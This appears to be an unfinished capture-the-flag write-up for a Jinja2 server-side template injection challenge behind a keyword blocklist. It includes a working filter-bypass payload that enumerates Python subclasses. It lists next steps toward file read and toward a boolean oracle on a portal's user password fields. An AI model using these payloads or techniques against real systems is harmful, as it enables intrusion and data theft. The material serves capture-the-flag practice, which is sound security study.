# Partial analysis — Elden Lord: Messmer the Impaler

**Status: UNSOLVED.** This folder contains the provided source only, plus notes
from the analysis attempt, so a future solver can continue from here.

## Provided files

See `files/` — this is the complete runnable challenge source (`app.py`,
`Dockerfile`, `docker-compose.yml`, `start.sh`, `README.md`, `requirements.txt`).

## What the challenge asks

`POST /decree` renders the `decree` field through a bare Jinja2 `Environment`
(`env.from_string(d).render(request=request)`). A `warded()` check rejects any
decree containing one of these tokens:

```
{{ }} _ . [ ] ' " \ ~ class base mro subclass global builtin import
os popen system subprocess eval exec open read flag config self lipsum
cycler url flashed getattr char chr
```

The goal stated in the README is to read `flag.txt` from the Flask container
(it is written from `MESSMER_FLAG` at startup).

## Notes from the attempt

- Because `{{` and `}}` are blocked, the payload must use `{% ... %}`
  statements and `{% print(...) %}`.
- Underscore, dot, brackets and quotes are all blocked, so attribute names
  must be built at runtime, e.g. `dict(a=1,r=1,g=1,s=1)|list|join` -> `args`,
  and accessed with the `|attr()` filter.
- A working filter-only payload was found that enumerates subclasses:

  ```jinja
  {% set a=request|attr(dict(a=1,r=1,g=1,s=1)|list|join) %}
  {% set g=dict(g=1,e=1,t=1)|list|join %}
  {% set c=a|attr(g)(dict(c=1)|list|join) %}
  {% set m=a|attr(g)(dict(m=1)|list|join) %}
  {% set s=a|attr(g)(dict(s=1)|list|join) %}
  {% set e=dict()|list|join %}
  {% set o=(e|attr(c))|attr(m)|last %}
  {% set subs=o|attr(s)() %}
  {% for x in subs %}{% print(loop|attr(dict(i=1,n=1,d=1,e=1,x=1)|list|join)) %}:{% print(x) %}
  {% endfor %}
  ```

- The live site is a separate portal at the same host. `/lands-between/*`
  proxies to the Flask app but returns `Forbidden: Portal key required`.
  The portal is an Express app with a Prisma `/api/filter` endpoint; its User
  model exposes `username`, `email`, `password`. The portal key was not found.
- The portal also accepts great runes via `POST /api/rune/submit` with a
  `flag` field (Mohg, Morgott, Radagon) — those flags come from other
  challenges and were not available.

## Next steps to try

1. Continue the subclass walk to find a file-read primitive
   (`subprocess.Popen`, `FileIO`, `catch_warnings`, ` linea`, etc.) using
   only filter-built strings.
2. Investigate the portal key: game progression / rune submission / the
   Prisma filter boolean oracle on seller fields.
3. Check whether the Flask app is exposed directly (another host/port)
   without the portal-key gate.
